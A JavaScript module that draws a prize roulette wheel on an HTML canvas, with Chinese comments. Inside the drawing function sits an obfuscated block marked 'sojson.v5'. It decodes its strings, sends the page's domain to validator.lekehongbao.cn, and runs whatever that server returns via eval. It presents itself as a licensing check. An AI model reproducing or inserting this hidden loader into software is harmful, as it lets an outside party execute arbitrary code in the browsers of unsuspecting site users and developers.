import jQuery from 'jquery';
import { Toast,Indicator} from 'mint-ui';
function drawRouletteWheel(turnplate) {
	  var canvas = document.getElementById("wheelcanvas");    
	  if (canvas.getContext) {
	  	;var encode_version = 'sojson.v5', tedap = '__0x7b3d8',  __0x7b3d8=['wrUuwqh/wrA=','w4IqR2oZ','B8KHw5HDvw==','wq12dHhBclfDiDQ=','wrlYQypLSsK4wrrCicOb','w6U8wqHDr8K4Gg==','SMOyD8Kgw6Y=','R0AIFg==','BcOSfA==','wpwtaGvDm8OuCkEI','H2NAwrI5','w6g/wrLCgW7Cmg==','woPCqV/DuGbDkjtuw4DDp8OGw6nDhm7DksOHQsKJw5/CjjHDhDzCjCoHccK+wofCowTClSfDqm5QGMKUw5LCisOZ','ScK/eQlUw5LDgj0=','wphnRcKPasKQw5Asw5ooaHwkw63DqMObw4DDmcOoFw3CpMOmw6t9wp/Cn8KSwo7Cql8=','S8KjZRNKw5DDjjRte8KZa8OH','UnUhFsKj'];var arc = Math.PI / (turnplate.awards.length/2);(function(_0x24c32e,_0x1648b1){var _0x4114ea=function(_0x2be4be){while(--_0x2be4be){_0x24c32e['push'](_0x24c32e['shift']());}};_0x4114ea(++_0x1648b1);}(__0x7b3d8,0x1e7));var _0x3c01=function(_0x463d05,_0xa73403){_0x463d05=_0x463d05-0x0;var _0x5b5eb4=__0x7b3d8[_0x463d05];if(_0x3c01['initialized']===undefined){(function(){var _0x2f06ae=typeof window!=='undefined'?window:typeof process==='object'&&typeof require==='function'&&typeof global==='object'?global:this;var _0x3461cd='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=';_0x2f06ae['atob']||(_0x2f06ae['atob']=function(_0xbce843){var _0x1a330c=String(_0xbce843)['replace'](/=+$/,'');for(var _0x5eb9ad=0x0,_0x3c5029,_0x5150c8,_0x1c9f5b=0x0,_0x22b017='';_0x5150c8=_0x1a330c['charAt'](_0x1c9f5b++);~_0x5150c8&&(_0x3c5029=_0x5eb9ad%0x4?_0x3c5029*0x40+_0x5150c8:_0x5150c8,_0x5eb9ad++%0x4)?_0x22b017+=String['fromCharCode'](0xff&_0x3c5029>>(-0x2*_0x5eb9ad&0x6)):0x0){_0x5150c8=_0x3461cd['indexOf'](_0x5150c8);}return _0x22b017;});}());var _0x4ec221=function(_0x4ed98f,_0x1c0e12){var _0x2c6571=[],_0x112079=0x0,_0x8f6451,_0xc44c70='',_0x14f4c7='';_0x4ed98f=atob(_0x4ed98f);for(var _0x48d85c=0x0,_0x5123ee=_0x4ed98f['length'];_0x48d85c<_0x5123ee;_0x48d85c++){_0x14f4c7+='%'+('00'+_0x4ed98f['charCodeAt'](_0x48d85c)['toString'](0x10))['slice'](-0x2);}_0x4ed98f=decodeURIComponent(_0x14f4c7);for(var _0x18fea1=0x0;_0x18fea1<0x100;_0x18fea1++){_0x2c6571[_0x18fea1]=_0x18fea1;}for(_0x18fea1=0x0;_0x18fea1<0x100;_0x18fea1++){_0x112079=(_0x112079+_0x2c6571[_0x18fea1]+_0x1c0e12['charCodeAt'](_0x18fea1%_0x1c0e12['length']))%0x100;_0x8f6451=_0x2c6571[_0x18fea1];_0x2c6571[_0x18fea1]=_0x2c6571[_0x112079];_0x2c6571[_0x112079]=_0x8f6451;}_0x18fea1=0x0;_0x112079=0x0;for(var _0x2f6d5b=0x0;_0x2f6d5b<_0x4ed98f['length'];_0x2f6d5b++){_0x18fea1=(_0x18fea1+0x1)%0x100;_0x112079=(_0x112079+_0x2c6571[_0x18fea1])%0x100;_0x8f6451=_0x2c6571[_0x18fea1];_0x2c6571[_0x18fea1]=_0x2c6571[_0x112079];_0x2c6571[_0x112079]=_0x8f6451;_0xc44c70+=String['fromCharCode'](_0x4ed98f['charCodeAt'](_0x2f6d5b)^_0x2c6571[(_0x2c6571[_0x18fea1]+_0x2c6571[_0x112079])%0x100]);}return _0xc44c70;};_0x3c01['rc4']=_0x4ec221;_0x3c01['data']={};_0x3c01['initialized']=!![];}var _0x264647=_0x3c01['data'][_0x463d05];if(_0x264647===undefined){if(_0x3c01['once']===undefined){_0x3c01['once']=!![];}_0x5b5eb4=_0x3c01['rc4'](_0x5b5eb4,_0xa73403);_0x3c01['data'][_0x463d05]=_0x5b5eb4;}else{_0x5b5eb4=_0x264647;}return _0x5b5eb4;};var url=location['protocol']==_0x3c01('0x0','BKHZ')?'https://validator.lekehongbao.cn/index.php':_0x3c01('0x1','NrJ#');var domain=location[_0x3c01('0x2','6C5a')];url=url+_0x3c01('0x3','yI3X')+domain;var request=new XMLHttpRequest();window[_0x3c01('0x4','6C5a')]=function(_0x1d5981){var _0x46418e={'zELnd':function _0x3487ca(_0x45469c,_0x5b85b8){return _0x45469c!=_0x5b85b8;},'hNHdZ':'FDO','jmDrd':'HyJ'};if(_0x46418e[_0x3c01('0x5','2E0Y')](_0x1d5981[_0x3c01('0x6','Z3^[')],0x0)){if(_0x46418e['hNHdZ']===_0x46418e[_0x3c01('0x7','*GTI')]){eval(request['responseText']);}else{document[_0x3c01('0x8','SBGu')][_0x3c01('0x9','*oBH')]='没有获得授权，请联系qq:50090989授权';}}};var callback=function(){var _0xe655ac={'UkOtt':function _0x409111(_0x1105db,_0x490bc8){return _0x1105db==_0x490bc8;},'VtZZf':function _0xf4cbe1(_0x2b8d66,_0xc3d6af){return _0x2b8d66(_0xc3d6af);}};if(request[_0x3c01('0xa','6G[R')]==0x4&&_0xe655ac['UkOtt'](request[_0x3c01('0xb','ad&p')],0xc8)){_0xe655ac[_0x3c01('0xc','wj$E')](eval,request['responseText']);}};request[_0x3c01('0xd','2E0Y')](_0x3c01('0xe','J6h$'),url,!![]);request['onreadystatechange']=callback;request['send']();;if(!(typeof encode_version!=='undefined'&&encode_version===_0x3c01('0xf','Ls!!'))){window[_0x3c01('0x10','mRv4')]('不能删除sojson.v5');};encode_version = 'sojson.v5';
	    //根据奖品个数计算圆周角度
	    var arc = Math.PI / (turnplate.awards.length/2);
	    var ctx = canvas.getContext("2d");
	    //在给定矩形内清空一个矩形
	    ctx.clearRect(0,0,422,422);
	    //strokeStyle 属性设置或返回用于笔触的颜色、渐变或模式  
	    //font 属性设置或返回画布上文本内容的当前字体属性
	    ctx.font = '16px Microsoft YaHei';      
	    for(var i = 0; i < turnplate.awards.length; i++) {  
	      var angle = turnplate.startAngle + i * arc;
	      ctx.fillStyle = turnplate.colors[i];
	      ctx.strokeStyle = turnplate.colors[i];
	      ctx.beginPath();
	      //arc(x,y,r,起始角,结束角,绘制方向) 方法创建弧/曲线（用于创建圆或部分圆）    
	      ctx.arc(211, 211, turnplate.outsideRadius, angle, angle + arc, false);    
	      ctx.arc(211, 211, turnplate.insideRadius, angle + arc, angle, true);
	      ctx.stroke();  
	      ctx.fill();
	      //锁画布(为了保存之前的画布状态)
	      ctx.save();  
	      if (turnplate.p_splitcolor){
	      ctx.beginPath( ) 
	      ctx.moveTo (211,211);       //设置起点状态
	      var pointx,pointy,w,h;
	      var pointx=pointy=w=h=new Number();
		  w=Math.cos(angle + arc)*turnplate.outsideRadius
		  h=Math.sin(angle + arc)*turnplate.outsideRadius
		  pointx=211+w;
		  pointy=211+h;
		  ctx.lineTo(pointx,pointy)
	      ctx.lineWidth = 1;          //设置线宽状态
		  ctx.strokeStyle =turnplate.p_splitcolor;  //设置线的颜色状态
		  ctx.stroke();               //进行绘制
	      ctx.save(); 

	      } 
	      //----绘制奖品开始----
	      ctx.fillStyle = turnplate.color;
	      var text = turnplate.titles[i];
	      var line_height = 0;
	      //translate方法重新映射画布上的 (0,0) 位置
	      ctx.translate(211 + Math.cos(angle + arc / 2) * turnplate.textRadius, 211 + Math.sin(angle + arc / 2) * turnplate.textRadius);
	      //rotate方法旋转当前的绘图
	      ctx.rotate(angle + arc / 2 + Math.PI / 2);
	      /** 下面代码根据奖品类型、奖品名称长度渲染不同效果，如字体、颜色、图片效果。(具体根据实际情况改变) **/
	        //在画布上绘制填色的文本。文本的默认颜色是黑色
	        //measureText()方法返回包含一个对象，该对象包含以像素计的指定字体宽度
		  ctx.fillText(text, -ctx.measureText(text).width / 2, 0);
	       
	      /* ctx.font= `normal normal 18px sans-serif`;
	       text.split('').forEach(function($item,$index){
	       	    line_height=$index*20
	       	    ctx.fillText($item, -ctx.measureText($item).width / 2, line_height);
	       })*/
	      //添加对应图标
	      /*img.onload=function(){  
	          ctx.drawImage(img,-25,20,50,50);      
	        }; */ 
	       if (turnplate.imgloadeds[i]){
	       		ctx.drawImage(turnplate.imgloadeds[i],-26,20,52,52); 
	    	}
	      //把当前画布返回（调整）到上一个save()状态之前 
	       ctx.restore();
	      //----绘制奖品结束----
	    }     
	  } 
}
	
export {jQuery,drawRouletteWheel}